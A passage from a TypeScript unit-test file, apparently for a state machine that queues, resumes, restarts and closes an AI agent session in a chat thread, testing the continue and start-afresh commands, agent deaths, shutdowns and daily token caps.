    assert.deepEqual(play.send({ type: 'slot', granted: false, position: 2 }), []);
    assert.equal(play.state.queuePosition, undefined);
  });

  it('keeps no time of the wait: a session that waits is the same however long it has waited', () => {
    // The message of a waiting session shows no time, so the state holds none that could go stale.
    const waited = (ms: number): Play => {
      const play = dormant();
      play.send(begin());
      play.pass(ms);
      play.send({ type: 'slot', granted: false, position: 2 });
      return play;
    };
    const [soon, late] = [waited(SECOND), waited(60 * MINUTE)];
    assert.deepEqual(soon.state, late.state);
    soon.send(granted);
    late.pass(MINUTE);
    late.send(granted);
    assert.equal(soon.stage, 'opening');
    assert.deepEqual(soon.state, late.state);
  });

  it('gives back a slot that is granted to a session that does not wait for one', () => {
    for (const example of EXAMPLE_NAMES) {
      if (example === 'queued') continue;
      const play = EXAMPLES[example]();
      const before = play.state;
      assert.deepEqual(play.send(granted), [{ type: 'slot_release' }], example);
      assert.equal(play.state, before, example);
    }
  });
});

/**
 * Ways a session comes to have nothing to continue where a continue acts: its record knows no
 * conversation, and no message waits in it. How it came there, and the stage it is in then.
 * Every card with the continue button can be pressed in one of them.
 */
const NOTHING_TO_CONTINUE: readonly [where: string, build: () => Play, stage: Stage][] = [
  [
    'a task whose first turn a restart cut before its agent had announced a conversation, as the next start settles it',
    () => new Play(recordOf({ controlTs: CONTROL_TS })),
    'dormant',
  ],
  [
    'a task whose first turn the owner stopped before its agent had announced a conversation',
    () => played(opening(), opened, stop('owner'), ended),
    'dormant',
  ],
  [
    'a task whose agent died in its first turn before it had announced a conversation',
    () => played(opening(), opened, fatal(true), ended),
    'dormant',
  ],
  ['a task the owner stopped while it waited for a slot', () => played(queued(), stop('owner')), 'dormant'],
  ['a task whose first message the owner took back', () => played(queued(), retract('m-1')), 'dormant'],
  ['a conversation the owner dropped', () => played(known(), fresh), 'dormant'],
  [
    'an agent that opened after the owner took every message back',
    () => played(opening(), retract('m-1'), opened),
    'idle',
  ],
  ['a conversation the owner dropped, while its agent closes', () => played(idle(), fresh), 'closing'],
  [
    'a task the cap of the day kept from starting and the owner then took back, while its agent closes',
    () => played(cappedClosing(), retract('m-1')),
    'closing',
  ],
];

describe('resume', () => {
  it('sends what the continue button says, as a message with an id of its own and the mark of the continue message', () => {
    const play = idle();
    const effects = play.send(resume);
    const continued = { id: `${MESSAGE_ID_PREFIX}-1`, text: CONTINUE_TEXT, continuation: true };
    assert.deepEqual(effects[0], { type: 'agent_send', message: continued });
    assert.equal(words(effects), 'agent_send activity start:turn start:tick stop:idle');

    // At rest the message waits for the agent that resumes the conversation the record knows.
    const resting = known();
    assert.equal(words(resting.send(resume)), 'slot_request activity');
    assert.deepEqual(resting.state.record.waiting, [continued]);
    assert.deepEqual(of(resting.send(granted), 'agent_open'), [
      { type: 'agent_open', resume: AGENT_SESSION },
    ]);
    assert.deepEqual(sent(resting.send(opened)), [continued.id]);
  });

  it('adds nothing when messages are already waiting: they are what continues', () => {
    const play = new Play(recordOf({ waiting: [message('m-1'), message('m-2')] }));
    assert.equal(words(play.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);
    assert.equal(play.stage, 'queued');
  });

  for (const [where, build, stage] of NOTHING_TO_CONTINUE) {
    it(`starts nothing where there is nothing to continue, and says so: ${where}`, () => {
      const play = build();
      assert.equal(play.stage, stage);
      assert.equal(play.state.record.agentSessionId, undefined);
      assert.deepEqual(waitingIds(play), []);
      const before = play.state;
      const from = play.steps.length;
      play.pass(MINUTE);
      // The word is all there is: a short answer to what the owner just did, which mentions nobody.
      assert.deepEqual(play.send(resume), [
        { type: 'say', what: { kind: 'nothing_to_continue' }, durable: false, mention: false },
      ]);
      // No message of the button was made, no slot is asked for and no agent is opened.
      assert.deepEqual(play.state, { ...before, record: { ...before.record, activeAt: play.now } });
      assert.equal(play.ids.next(MESSAGE_ID_PREFIX), `${MESSAGE_ID_PREFIX}-1`, 'no id went to a message');
      // A second press is answered the same.
      assert.deepEqual(said(play.send(resume)), [{ kind: 'nothing_to_continue' }]);
      // Neither does anything start when an agent that was closing has ended.
      if (play.state.agent === 'closing') {
        assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
        assert.equal(play.stage, 'dormant');
      }
      const since = play.steps.slice(from).flatMap((step) => step.effects);
      assert.deepEqual(since.filter((effect) => effect.type.startsWith('agent_')).map(word), []);
      assert.deepEqual(of(since, 'slot_request'), []);
    });

    it(`says that there is nothing to continue on a day whose cap is used up as well, in place of the cap: ${where}`, () => {
      const play = build();
      play.tokensToday = LIMITS.dailyTokenCap + 5;
      assert.deepEqual(said(play.send(resume)), [{ kind: 'nothing_to_continue' }]);
      assert.equal(play.stage, stage);
      assert.deepEqual(waitingIds(play), []);
    });

    it(`starts the task with a message that arrives afterwards, which is all its agent is handed: ${where}`, () => {
      const play = build();
      // A day whose cap is not used up, also where the cap of an earlier day had closed the agent.
      play.tokensToday = 0;
      const from = play.steps.length;
      play.play(resume, reply('m-9'));
      if (play.state.agent === 'closing') play.send(ended);
      if (play.stage === 'queued') play.play(granted, opened);
      const since = play.steps.slice(from).flatMap((step) => step.effects);
      assert.equal(play.stage, 'running');
      assert.deepEqual(sent(since), ['m-9']);
      // An agent that is opened for it resumes nothing: the message begins a conversation.
      for (const open of of(since, 'agent_open')) assert.equal('resume' in open, false);
    });
  }

  it('continues wherever something is left to continue: a conversation the record knows, or a message that waits', () => {
    // A message waits in a session that knows no conversation: it carries the task, and is what continues.
    const waits = resting('m-1');
    assert.equal(waits.state.record.agentSessionId, undefined);
    assert.equal(words(waits.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(waits), ['m-1']);
    assert.deepEqual(of(waits.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
    assert.deepEqual(sent(waits.send(opened)), ['m-1']);

    // So it is while the agent closes: the message that waits goes on by itself when it has ended.
    const closingWith = played(idle(), fresh, reply('m-2'));
    assert.deepEqual(closingWith.send(resume), []);
    assert.deepEqual(waitingIds(closingWith), ['m-2']);
    assert.equal(of(closingWith.send(ended), 'slot_request').length, 1);

    // A conversation with nothing waiting: the button sends what it says to the agent that resumes it.
    const conversation = known();
    conversation.play(resume, granted);
    assert.deepEqual(of(conversation.effects, 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
    assert.deepEqual(sent(conversation.send(opened)), [`${MESSAGE_ID_PREFIX}-1`]);

    // The conversation counts from the moment the agent announces it, also while a first turn is being stopped.
    const stopped = played(opening(), opened, stop('owner'));
    assert.equal(stopped.state.record.agentSessionId, undefined);
    assert.deepEqual(said(stopped.send(resume)), [{ kind: 'nothing_to_continue' }]);
    stopped.send(announced);
    assert.deepEqual(stopped.send(resume), []);
    assert.deepEqual(waitingIds(stopped), [`${MESSAGE_ID_PREFIX}-1`]);
  });

  it('answers a continue in a conversation that is lost with the way to a new one, whatever is left of it, and makes no continue message', () => {
    const lost: Saying = { kind: 'cannot_continue', undelivered: 0 };
    const plain = failed();
    assert.deepEqual(said(plain.send(resume)), [lost]);
    // A record that says the conversation is lost and names none, as a store may hold one.
    const unnamed = new Play(recordOf({ phase: 'failed' }));
    assert.deepEqual(said(unnamed.send(resume)), [lost]);
    // The owner's messages that wait are counted, and starting afresh begins with them.
    const held = played(failed(), reply('m-2'), reply('m-3'));
    assert.deepEqual(held.send(resume), [
      { type: 'say', what: { kind: 'cannot_continue', undelivered: 2 }, durable: true, mention: false },
    ]);
    for (const play of [plain, unnamed, held]) {
      assert.equal(play.stage, 'failed');
      assert.equal(
        play.state.record.waiting.some((waits) => waits.continuation === true),
        false,
      );
      assert.equal(play.ids.next(MESSAGE_ID_PREFIX), `${MESSAGE_ID_PREFIX}-1`, 'no id went to a message');
    }
  });

  it('answers a continue while the agent of a conversation that was just lost is still closing as in a conversation that is lost: no continue message waits for the agent to end', () => {
    // The agent died in a way that cannot be resumed, in the middle of a turn and between turns,
    // and its stream of events has not ended.
    const builds: [how: string, build: () => Play, waits: string[]][] = [
      ['during a turn', () => played(running(), fatal(false)), []],
      ['between two turns', () => played(idle(), fatal(false)), []],
      ['while it closed', () => played(closing(), fatal(false)), []],
      ['with a reply waiting', () => played(running(), fatal(false), reply('m-2')), ['m-2']],
    ];
    for (const [how, build, waits] of builds) {
      const play = build();
      assert.equal(play.stage, 'closing', how);
      assert.deepEqual(play.state.died, { message: 'the process exited', lost: true }, how);
      assert.deepEqual(
        play.send(resume),
        [
          {
            type: 'say',
            what: { kind: 'cannot_continue', undelivered: waits.length },
            // Kept across a restart exactly where it names a message of the owner that waits.
            durable: waits.length > 0,
            mention: false,
          },
        ],
        how,
      );
      assert.deepEqual(waitingIds(play), waits, how);
      assert.equal(
        play.ids.next(MESSAGE_ID_PREFIX),
        `${MESSAGE_ID_PREFIX}-1`,
        `${how}: no id went to a message`,
      );
      // The agent has ended: the conversation is lost, with what the owner sent and nothing else.
      const lost: Saying = { ...diedOf('the process exited'), lost: true, undelivered: waits.length };
      assert.deepEqual(said(play.send(ended)), [lost], how);
      assert.equal(play.stage, 'failed', how);
      assert.deepEqual(waitingIds(play), waits, how);
    }

    // A death that can be resumed loses nothing: the continue message waits, and stays behind
    // for the owner when the agent has ended.
    const resumable = played(running(), fatal(true));
    assert.deepEqual(resumable.send(resume), []);
    assert.deepEqual(waitingIds(resumable), [`${MESSAGE_ID_PREFIX}-1`]);
    assert.deepEqual(sayOf(resumable.send(ended), 'agent_died').what.undelivered, 0);
    assert.equal(resumable.stage, 'dormant');
    assert.deepEqual(waitingIds(resumable), [`${MESSAGE_ID_PREFIX}-1`]);
  });

  it('lets the continue message wait while the agent closes, once, and only when nothing else waits', () => {
    const play = closing();
    assert.deepEqual(play.send(resume), []);
    assert.deepEqual(play.state.record.waiting, [
      { id: `${MESSAGE_ID_PREFIX}-1`, text: CONTINUE_TEXT, continuation: true },
    ]);
    assert.deepEqual(play.send(resume), []);
    assert.equal(play.state.record.waiting.length, 1);
    // The agent has ended: the session goes on by itself with it.
    assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release slot_request activity');

    const replied = closing();
    replied.send(reply('m-2'));
    assert.deepEqual(replied.send(resume), []);
    assert.deepEqual(waitingIds(replied), ['m-2']);
  });

  it('does nothing while the session is on its way or at work', () => {
    for (const build of [queued, opening, running, waiting]) {
      const play = build();
      const before = play.state;
      play.pass(MINUTE);
      assert.deepEqual(play.send(resume), []);
      assert.deepEqual(play.state, { ...before, record: { ...before.record, activeAt: play.now } });
    }
  });

  it('changes nothing when the continue message can get no id of its own, and logs that', () => {
    for (const build of [known, idle, closing]) {
      for (const id of ['', undefined, null, 7]) {
        const play = build();
        const ctx = { ...play.ctx(), newId: () => untyped<string>(id) };
        const { state, effects } = reduce(play.state, resume, ctx);
        const label = `${play.stage}, an id that is ${JSON.stringify(id)}`;
        // A message without an id could not be told from another, by the agent or by a retraction.
        assert.equal(state, play.state, label);
        assert.deepEqual(
          effects,
          [
            {
              type: 'log',
              level: 'error',
              message: 'an input could not be applied',
              fields: { input: 'resume', stage: play.stage, error: 'TypeError' },
            },
          ],
          label,
        );
      }
    }
  });
});

describe('fresh', () => {
  it('forgets the conversation of an idle session and closes its agent', () => {
    const play = idle();
    const effects = play.send(fresh);
    assert.deepEqual(effects, [
      { type: 'agent_close' },
      { type: 'say', what: { kind: 'fresh_start' }, durable: false, mention: false },
    ]);
    assert.equal(play.state.record.agentSessionId, undefined);
    assert.equal(play.stage, 'closing');
    // A `session` event that is still on its way does not bring the conversation back.
    play.send(announced);
    assert.equal(play.state.record.agentSessionId, undefined);
    play.play(reply('m-2'), ended);
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
    // The new agent announces a conversation, and that one is remembered.
    play.play(opened, agent({ type: 'session', agentSessionId: 'agent-session-2', model: MODEL }));
    assert.equal(play.state.record.agentSessionId, 'agent-session-2');
  });

  it('forgets the conversation of a dormant session and says so', () => {
    const play = new Play(recordOf({ agentSessionId: AGENT_SESSION, waiting: [message('m-1')] }));
    assert.deepEqual(said(play.send(fresh)), [{ kind: 'fresh_start' }]);
    assert.equal(play.state.record.agentSessionId, undefined);
    assert.equal(play.stage, 'dormant');
    assert.deepEqual(waitingIds(play), ['m-1']);
  });

  it('forgets the conversation while the agent closes and says so, also against a session event that is still to come', () => {
    for (const build of [stopping, closing]) {
      const play = build();
      assert.equal(play.state.record.agentSessionId, AGENT_SESSION);
      // The owner is answered at once: a short answer to what the owner just did.
      assert.deepEqual(play.send(fresh), [
        { type: 'say', what: { kind: 'fresh_start' }, durable: false, mention: false },
      ]);
      assert.equal(play.state.record.agentSessionId, undefined);
      assert.equal(play.state.forgotten, true);
      assert.equal(play.stage, 'closing');
      play.send(agent({ type: 'session', agentSessionId: 'agent-session-2', model: MODEL }));
      assert.equal(play.state.record.agentSessionId, undefined);
      // The next message starts a new conversation: the agent that follows resumes nothing.
      play.play(reply('m-2'), ended);
      assert.equal(play.state.forgotten, undefined);
      assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
      assert.deepEqual(sent(play.send(opened)), ['m-2']);
    }
  });

  it('leaves no conversation to be lost where it is dropped while the agent that lost it closes: the death is told as one that lost nothing, and the session rests dormant where nothing waits', () => {
    const play = played(running(), fatal(false));
    assert.deepEqual(play.state.died, { message: 'the process exited', lost: true });
    assert.deepEqual(said(play.send(fresh)), [{ kind: 'fresh_start' }]);
    assert.deepEqual(play.state.died, { message: 'the process exited', lost: false });
    assert.equal(play.state.record.agentSessionId, undefined);
    assert.deepEqual(said(play.send(ended)), [
      {
        kind: 'agent_died',
        message: 'the process exited',
        lost: false,
        undelivered: 0,
        unread: 0,
        dropped: 0,
      },
    ]);
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.record.phase, 'dormant');
    // Nothing is left to continue, and the next message starts a new conversation.
    assert.deepEqual(said(play.send(resume)), [{ kind: 'nothing_to_continue' }]);
    assert.equal(words(play.send(reply('m-2'))), 'slot_request activity');
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);

    // Dropped before the death, the conversation is not there to be lost either.
    const before = played(closing(), fresh, fatal(false));
    assert.deepEqual(before.state.died, { message: 'the process exited', lost: false });
    assert.equal(sayOf(before.send(ended), 'agent_died').what.lost, false);
    assert.equal(before.stage, 'dormant');

    // A message of the owner that waited starts the new conversation by itself when the agent
    // has ended: the death names no message as staying behind, and the agent that follows
    // resumes nothing.
    const held = played(running(), fatal(false), reply('m-2'), fresh);
    const end = held.send(ended);
    assert.equal(
      words(end),
      'stop:idle stop:turn stop:tick say:agent_died slot_release slot_request activity',
    );
    const died = sayOf(end, 'agent_died');
    assert.deepEqual([died.what.lost, died.what.undelivered, died.durable], [false, 0, true]);
    assert.equal(held.stage, 'queued');
    assert.deepEqual(waitingIds(held), ['m-2']);
    assert.deepEqual(of(held.send(granted), 'agent_open'), [{ type: 'agent_open' }]);
    assert.deepEqual(sent(held.send(opened)), ['m-2']);
  });

  it('drops the continue message that waits with the conversation it forgets, without a word of its own, and keeps what the owner sent', () => {
    const continued: OwnerMessage = { id: `${MESSAGE_ID_PREFIX}-1`, text: CONTINUE_TEXT, continuation: true };
    // Where a continue message waits, with the messages `behind` it that the owner sent since: at
    // rest, as a shutdown leaves it behind, and while an agent closes.
    const builds: [where: string, build: (behind: string[]) => Play, stage: Stage][] = [
      [
        'at rest',
        (behind) =>
          new Play(
            recordOf({
              agentSessionId: AGENT_SESSION,
              waiting: [continued, ...behind.map((id) => message(id))],
            }),
          ),
        'dormant',
      ],
      [
        'while the agent closes',
        (behind) => played(closing(), resume, ...behind.map((id) => reply(id))),
        'closing',
      ],
      [
        'while a turn is being stopped',
        (behind) => played(stopping(), resume, ...behind.map((id) => reply(id))),
        'closing',
      ],
    ];
    for (const [where, build, stage] of builds) {
      for (const waits of [[], ['m-8', 'm-9']]) {
        const play = build(waits);
        const label = `${where}, ${waits.length} messages of the owner behind it`;
        assert.equal(play.stage, stage, label);
        assert.deepEqual(waitingIds(play), [continued.id, ...waits], label);
        // One word, the answer to the command: nothing is said of the continue message.
        const from = play.steps.length;
        assert.deepEqual(
          play.send(fresh),
          [{ type: 'say', what: { kind: 'fresh_start' }, durable: false, mention: false }],
          label,
        );
        assert.deepEqual(waitingIds(play), waits, label);
        assert.equal(play.state.record.agentSessionId, undefined, label);
        assert.equal(invariantProblem(play.state), undefined, label);
        // No agent is ever handed it: what the owner sent starts the new conversation, or nothing starts.
        if (play.state.agent === 'closing') play.send(ended);
        if (play.stage === 'dormant' && waits.length > 0) play.send(resume);
        if (play.stage === 'queued') play.play(granted, opened);
        assert.equal(play.stage, waits.length > 0 ? 'running' : 'dormant', label);
        const since = play.steps.slice(from).flatMap((step) => step.effects);
        assert.deepEqual(sent(since), waits, label);
        for (const open of of(since, 'agent_open')) assert.equal('resume' in open, false, label);
      }
    }
  });

  it('makes a lost conversation dormant again, or starts the new one with what waits', () => {
    const empty = failed();
    assert.deepEqual(said(empty.send(fresh)), [{ kind: 'fresh_start' }]);
    assert.equal(empty.stage, 'dormant');
    assert.equal(empty.state.record.agentSessionId, undefined);
    assert.equal(empty.state.record.phase, 'dormant');

    const held = failed();
    held.send(reply('m-2'));
    assert.equal(words(held.send(fresh)), 'slot_request activity');
    assert.equal(held.stage, 'queued');
    assert.equal(held.state.slot, 'requested');
  });

  it('is refused while the session is on its way or at work, and changes nothing then', () => {
    for (const build of [queued, opening, running, waiting]) {
      const play = build();
      const before = play.state;
      assert.deepEqual(said(play.send(fresh)), [{ kind: 'busy' }]);
      assert.deepEqual(play.state, before);
    }
  });
});

/** What becomes of a reply that waits when its agent has ended, and of the session. */
type AfterTheEnd =
  | 'queued, the same conversation'
  | 'queued, a new conversation'
  | 'dormant, the reply behind'
  | 'failed, the reply behind'
  | 'dormant, the reply gone';

/**
 * The decision table of `agent_ended` for a session in which a reply of the owner waits: how
 * the agent came to end, what is said when it has ended (`-`: nothing; a stop and a death with
 * the number of messages they name as staying behind), and what becomes of the reply.
 *
 * The session goes on with the reply by itself unless something keeps the reply behind for the
 * owner: a shutdown, the cap of the day, a death. A thread that is gone takes the reply. A death
 * keeps nothing behind where the owner started afresh while that agent was closing, or closed
 * it by starting afresh: the reply then starts the new conversation, and the word about the
 * death names no message.
 */
const ENDED_WITH_A_REPLY: readonly [how: string, build: () => Play, word: string, then: AfterTheEnd][] = [
  [
    'an agent that sat idle was closed',
    () => played(closing(), reply('m-2')),
    '-',
    'queued, the same conversation',
  ],
  [
    'the owner started afresh, which closed the agent',
    () => played(idle(), fresh, reply('m-2')),
    '-',
    'queued, a new conversation',
  ],
  [
    'the owner stopped a turn',
    () => played(stopping(), reply('m-2')),
    'stopped:owner, 0 behind',
    'queued, the same conversation',
  ],
  [
    'a shutdown stopped a turn',
    () => played(running(), stop('shutdown'), reply('m-2')),
    'stopped:shutdown, 1 behind',
    'dormant, the reply behind',
  ],
  [
    'a shutdown found the agent closing',
    () => played(closing(), reply('m-2'), stop('shutdown')),
    'stopped:shutdown, 1 behind',
    'dormant, the reply behind',
  ],
  ['the cap of the day closed the agent', cappedIdle, '-', 'dormant, the reply behind'],
  ['the thread was gone', () => played(closing(), threadGone, reply('m-2')), '-', 'dormant, the reply gone'],
  [
    'the agent died in a way that can be resumed',
    () => played(running(), fatal(true), reply('m-2')),
    'agent_died, 1 behind',
    'dormant, the reply behind',
  ],
  [
    'the agent died and lost the conversation',
    () => played(running(), fatal(false), reply('m-2')),
    'agent_died, lost, 1 behind',
    'failed, the reply behind',
  ],
  [
    'the agent died in a way that can be resumed, and the owner started afresh',
    () => played(running(), fatal(true), reply('m-2'), fresh),
    'agent_died, 0 behind',
    'queued, a new conversation',
  ],
  [
    'the agent died and lost the conversation, and the owner started afresh',
    () => played(running(), fatal(false), reply('m-2'), fresh),
    'agent_died, 0 behind',
    'queued, a new conversation',
  ],
  [
    'the agent died, the owner started afresh, and the reply came behind that',
    () => played(running(), fatal(false), fresh, reply('m-2')),
    'agent_died, 0 behind',
    'queued, a new conversation',
  ],
  [
    'the owner started afresh, which closed the agent, and the agent died while it closed',
    () => played(idle(), fresh, reply('m-2'), fatal(false)),
    'agent_died, 0 behind',
    'queued, a new conversation',
  ],
  [
    'the owner started afresh while the agent closed, and the agent died then',
    () => played(closing(), fresh, fatal(true), reply('m-2')),
    'agent_died, 0 behind',
    'queued, a new conversation',
  ],
  [
    'the agent died, the owner started afresh and stopped, and the reply came behind the stop',
    () => played(running(), fatal(true), fresh, stop('owner'), reply('m-2')),
    'agent_died, 0 behind',
    'queued, a new conversation',
  ],
  [
    'the agent died, the owner started afresh, and a shutdown followed',
    () => played(running(), fatal(true), reply('m-2'), fresh, stop('shutdown')),
    'agent_died, 1 behind',
    'dormant, the reply behind',
  ],
  [
    'the cap of the day closed the agent, the agent died, and the owner started afresh',
    () => played(cappedIdle(), fatal(true), fresh),
    'agent_died, 1 behind',
    'dormant, the reply behind',
  ],
  [
    'the agent died, the owner started afresh, and the thread was gone',
    () => played(running(), fatal(true), fresh, threadGone, reply('m-2')),
    '-',
    'dormant, the reply gone',
  ],
];

/** What the end of an agent says, as the word of a row: a stop and a death with what they name as staying behind. */
function endWord(saying: Saying): string {
  if (saying.kind === 'stopped') return `stopped:${saying.reason}, ${saying.undelivered} behind`;
  if (saying.kind === 'agent_died')
    return `agent_died,${saying.lost ? ' lost,' : ''} ${saying.undelivered} behind`;
  return saying.kind;
}

describe('an agent that has ended while a reply waits', () => {
  for (const [how, build, word, then] of ENDED_WITH_A_REPLY) {
    const told = word === '-' ? 'nothing is said' : `the word is ${word}`;
    it(`where ${how}: ${told}; then ${then}`, () => {
      const play = build();
      assert.equal(play.stage, 'closing');
      assert.deepEqual(waitingIds(play), ['m-2']);
      const effects = play.send(ended);
      assert.deepEqual(said(effects).map(endWord), word === '-' ? [] : [word]);
      const [stage, what] = then.split(', ');
      assert.equal(play.stage, stage);
      // The session asks for a slot exactly where it goes on by itself.
      assert.equal(of(effects, 'slot_request').length, stage === 'queued' ? 1 : 0);
      assert.deepEqual(waitingIds(play), what === 'the reply gone' ? [] : ['m-2']);
      if (stage !== 'queued') return;
      // The agent that follows is handed the reply, and resumes the conversation unless the owner dropped it.
      const open = only(of(play.send(granted), 'agent_open'), 'agent that is opened');
      assert.equal(open.resume, what === 'the same conversation' ? AGENT_SESSION : undefined);
      assert.deepEqual(sent(play.send(opened)), ['m-2']);
    });
  }

  it('goes on by itself after a death only where the owner started afresh for the agent that died: a start afresh for an agent before it changes nothing', () => {
    // The owner drops the conversation at rest. The agent that is opened for the next message
    // dies with a reply waiting: nothing is opened again without the owner.
    const earlier = played(known(), fresh, reply('m-2'), granted, opened, fatal(true), reply('m-3'));
    assert.deepEqual(said(earlier.send(ended)), [{ ...diedOf('the process exited'), undelivered: 1 }]);
    assert.equal(earlier.stage, 'dormant');

    // The owner starts afresh while an agent closes, and the session goes on with a reply. The
    // agent that follows dies with another reply waiting, which stays behind.
    const before = played(idle(), fresh, reply('m-2'), ended, granted, opened, fatal(true), reply('m-3'));
    assert.equal(before.state.forgotten, undefined);
    assert.deepEqual(said(before.send(ended)), [{ ...diedOf('the process exited'), undelivered: 1 }]);
    assert.equal(before.stage, 'dormant');
    assert.deepEqual(waitingIds(before), ['m-3']);
  });

  it('comes to rest after a death and a start afresh where nothing waits: the death is told, and the next message starts the new conversation', () => {
    const builds: [how: string, build: () => Play][] = [
      ['the agent died, and the owner started afresh', () => played(running(), fatal(true), fresh)],
      [
        'the agent lost the conversation, and the owner started afresh',
        () => played(running(), fatal(false), fresh),
      ],
      [
        'the owner started afresh, and the agent died while it closed',
        () => played(idle(), fresh, fatal(false)),
      ],
    ];
    for (const [how, build] of builds) {
      const play = build();
      const effects = play.send(ended);
      assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:agent_died slot_release', how);
      assert.deepEqual(said(effects), [diedOf('the process exited')], how);
      assert.equal(play.stage, 'dormant', how);
      assert.equal(play.state.forgotten, undefined, how);
      assert.equal(words(play.send(reply('m-9'))), 'slot_request activity', how);
      assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open' }], how);
      assert.deepEqual(sent(play.send(opened)), ['m-9'], how);
    }
  });
});

/** The id of the continue message of a play that made no other. */
const CONTINUE_ID = `${MESSAGE_ID_PREFIX}-1`;

/**
 * A task whose owner pressed continue while it was at rest with a conversation: it waits for a
 * slot, and what waits in it is the continue message, with the replies `behind` it.
 */
function continued(...behind: string[]): Play {
  return played(known(), resume, ...behind.map((id) => reply(id)));
}

/** A message of the owner that is handed in with the mark of the continue message. */
function handedInMarked(id: string): OwnerMessage {
  return { ...message(id), continuation: true };
}

/**
 * Every word that names a number of messages, said where the continue message waits or goes:
 * how the session comes there with `behind` replies of the owner behind the continue message,
 * the inputs that follow, the last of which says the word, and the word with the number it has
 * to name.
 */
const BESIDE_THE_CONTINUE: readonly [
  when: string,
  build: (behind: string[]) => Play,
  inputs: SessionInput[],
  word: (owners: number) => Saying,
][] = [
  [
    'a shutdown finds the task waiting for its slot',
    (behind) => continued(...behind),
    [stop('shutdown')],
    (owners) => ({ kind: 'stopped', reason: 'shutdown', undelivered: owners, dropped: 0, unread: 0 }),
  ],
  [
    'a shutdown found the agent closing, and the agent has ended',
    (behind) => played(closing(), resume, ...behind.map((id) => reply(id))),
    [stop('shutdown'), ended],
    (owners) => ({ kind: 'stopped', reason: 'shutdown', undelivered: owners, dropped: 0, unread: 0 }),
  ],
  [
    'a shutdown found the agent being opened, and the agent could not be opened',
    (behind) => played(continued(...behind), granted),
    [stop('shutdown'), { type: 'open_failed', message: 'no such binary' }],
    (owners) => ({ kind: 'stopped', reason: 'shutdown', undelivered: owners, dropped: 0, unread: 0 }),
  ],
  [
    'the owner stops the task while it waits for its slot',
    (behind) => continued(...behind),
    [stop('owner')],
    (owners) => ({ kind: 'stopped', reason: 'owner', undelivered: 0, dropped: owners, unread: 0 }),
  ],
  [
    'the owner stopped while the agent was closing, and the agent has ended',
    (behind) => played(closing(), resume, ...behind.map((id) => reply(id))),
    [stop('owner'), ended],
    (owners) => ({ kind: 'stopped', reason: 'owner', undelivered: 0, dropped: owners, unread: 0 }),
  ],
  [
    'the agent died in a way that can be resumed, and has ended',
    (behind) => played(running(), fatal(true), resume, ...behind.map((id) => reply(id))),
    [ended],
    (owners) => ({ ...diedOf('the process exited'), undelivered: owners }),
  ],
  [
    'the agent died, the owner stopped, and the agent has ended',
    (behind) => played(running(), fatal(true), resume, ...behind.map((id) => reply(id))),
    [stop('owner'), ended],
    (owners) => ({ ...diedOf('the process exited'), dropped: owners }),
  ],
  [
    'the agent that was to go on could not be opened',
    (behind) => played(continued(...behind), granted),
    [{ type: 'open_failed', message: 'no such binary' }],
    (owners) => ({ kind: 'open_failed', message: 'no such binary', undelivered: owners }),
  ],
  [
    'the owner stops a task at rest',
    (behind) => played(continued(...behind), stop('shutdown')),
    [stop('owner')],
    (owners) => (owners > 0 ? { kind: 'waiting_dropped', count: owners } : { kind: 'nothing_running' }),
  ],
  [
    'the owner takes back the message a task began with, which waits behind it',
    (behind) => played(known(), resume, begin('m-first'), ...behind.map((id) => reply(id))),
    [retract('m-first')],
    (owners) => ({ kind: 'retracted', dropped: owners }),
  ],
];

describe('the continue message', () => {
  it('is the one message that carries the mark: a message that is handed in with it is taken as a message of the owner, without it', () => {
    // Where the message waits, it waits as the owner's.
    const waits: [where: string, build: () => Play][] = [
      ['at rest', known],
      ['queued', queued],
      ['opening', opening],
      ['closing', closing],
      ['failed', failed],
    ];
    for (const [where, build] of waits) {
      const play = build();
      const before = play.state.record.waiting;
      play.send({ type: 'message', message: handedInMarked('m-9') });
      assert.deepEqual(play.state.record.waiting, [...before, message('m-9')], where);
      assert.equal(invariantProblem(play.state), undefined, where);
    }
    // Where it is handed to the agent at once, the agent gets it as the owner's.
    for (const build of [running, idle]) {
      const play = build();
      assert.deepEqual(
        of(play.send({ type: 'message', message: handedInMarked('m-9') }), 'agent_send'),
        [{ type: 'agent_send', message: message('m-9') }],
        play.stage,
      );
    }
    // The message a session begins with keeps what the bridge wrote down with it.
    const begun = dormant();
    begun.send({ type: 'begin', message: { ...firstMessage('m-1'), continuation: true } });
    assert.deepEqual(begun.state.record.waiting, [firstMessage('m-1')]);
    // Whatever stands under the name of the mark goes: a record holds it as `true` or not at all.
    for (const mark of [false, null, 0, 'true', undefined]) {
      const play = known();
      play.send({ type: 'message', message: { ...message('m-9'), continuation: untyped<true>(mark) } });
      assert.deepEqual(play.state.record.waiting, [message('m-9')], JSON.stringify(mark));
    }
    // It is counted as what it is, and no conversation takes it along.
    const counted = played(known(), { type: 'message', message: handedInMarked('m-9') });
    assert.deepEqual(said([...counted.send(stop('shutdown')), ...counted.send(fresh)]), [
      { kind: 'stopped', reason: 'shutdown', undelivered: 1, dropped: 0, unread: 0 },
      { kind: 'fresh_start' },
    ]);
    assert.deepEqual(counted.state.record.waiting, [message('m-9')]);
  });

  it('goes with a conversation that is lost: a fatal event that is not resumable drops it in the same answer, without a word, and what the owner sent stays', () => {
    const play = played(closing(), resume, reply('m-2'));
    assert.deepEqual(waitingIds(play), [CONTINUE_ID, 'm-2']);
    assert.deepEqual(play.send(fatal(false)), []);
    assert.deepEqual(play.state.died, { message: 'the process exited', lost: true });
    assert.deepEqual(waitingIds(play), ['m-2']);
    // The death names the message of the owner, and starting afresh begins with it and nothing else.
    const died = sayOf(play.send(ended), 'agent_died').what;
    assert.deepEqual([died.lost, died.undelivered], [true, 1]);
    assert.equal(play.stage, 'failed');
    assert.equal(words(play.send(fresh)), 'slot_request activity');
